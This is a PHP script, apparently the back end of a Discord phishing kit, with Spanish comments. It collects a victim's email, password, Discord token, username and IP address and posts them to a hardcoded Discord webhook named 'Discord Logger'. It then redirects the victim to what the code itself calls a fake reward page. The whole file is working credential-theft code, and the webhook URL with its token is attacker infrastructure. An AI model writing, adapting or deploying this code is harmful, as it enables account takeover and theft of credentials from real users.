<?php
session_start();

$webhook = 'https://discord.com/api/webhooks/1561521253607538719/wtBndjFbTxjEEoZWUk23md47UMZ8BF_gSF78VXxMK9qDB6Qe2ZBxAJB-Rgq-tvWDZgVS';

if (isset($_SESSION['valid_email'])) {
    $email    = $_SESSION['valid_email'];
    $password = $_SESSION['valid_password'];
    $token    = $_SESSION['token'];
    $user     = $_SESSION['user'] ?? [];
    $type     = '✅ Credenciales VÁLIDAS';
    $color    = 0x57F287;
} else {
    // Fallback (captcha o red)
    $email    = $_GET['email']    ?? '';
    $password = $_GET['password'] ?? '';
    $token    = null;
    $user     = [];
    $type     = isset($_GET['captcha']) ? '⚠️ Captcha — probablemente válidas' : '📡 Fallback de red';
    $color    = 0xFEE75C;
}

$fields = [
    ['name' => 'Email', 'value' => "```$email```", 'inline' => false],
    ['name' => 'Password', 'value' => "```$password```", 'inline' => false],
    ['name' => 'IP', 'value' => "```" . ($_SERVER['REMOTE_ADDR'] ?? '') . "```", 'inline' => true],
    ['name' => 'Tipo', 'value' => "```$type```", 'inline' => true],
];

if ($token) {
    $fields[] = ['name' => 'Token', 'value' => "```" . substr($token, 0, 60) . "...```", 'inline' => false];
}
if (!empty($user['username'])) {
    $fields[] = ['name' => 'Usuario', 'value' => "```{$user['username']}#{$user['discriminator']}```", 'inline' => true];
    $fields[] = ['name' => 'ID', 'value' => "```{$user['id']}```", 'inline' => true];
}

$payload = [
    'username' => 'Discord Logger',
    'embeds' => [[
        'title' => $type,
        'color' => $color,
        'fields' => $fields,
        'timestamp' => date('c'),
    ]]
];

$ch = curl_init($webhook);
curl_setopt_array($ch, [
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => json_encode($payload),
    CURLOPT_HTTPHEADER => ['Content-Type: application/json'],
    CURLOPT_RETURNTRANSFER => true,
]);
curl_exec($ch);
curl_close($ch);

// Redirigir a la página de recompensa falsa o a Discord
header('Location: /reward.html');
exit;
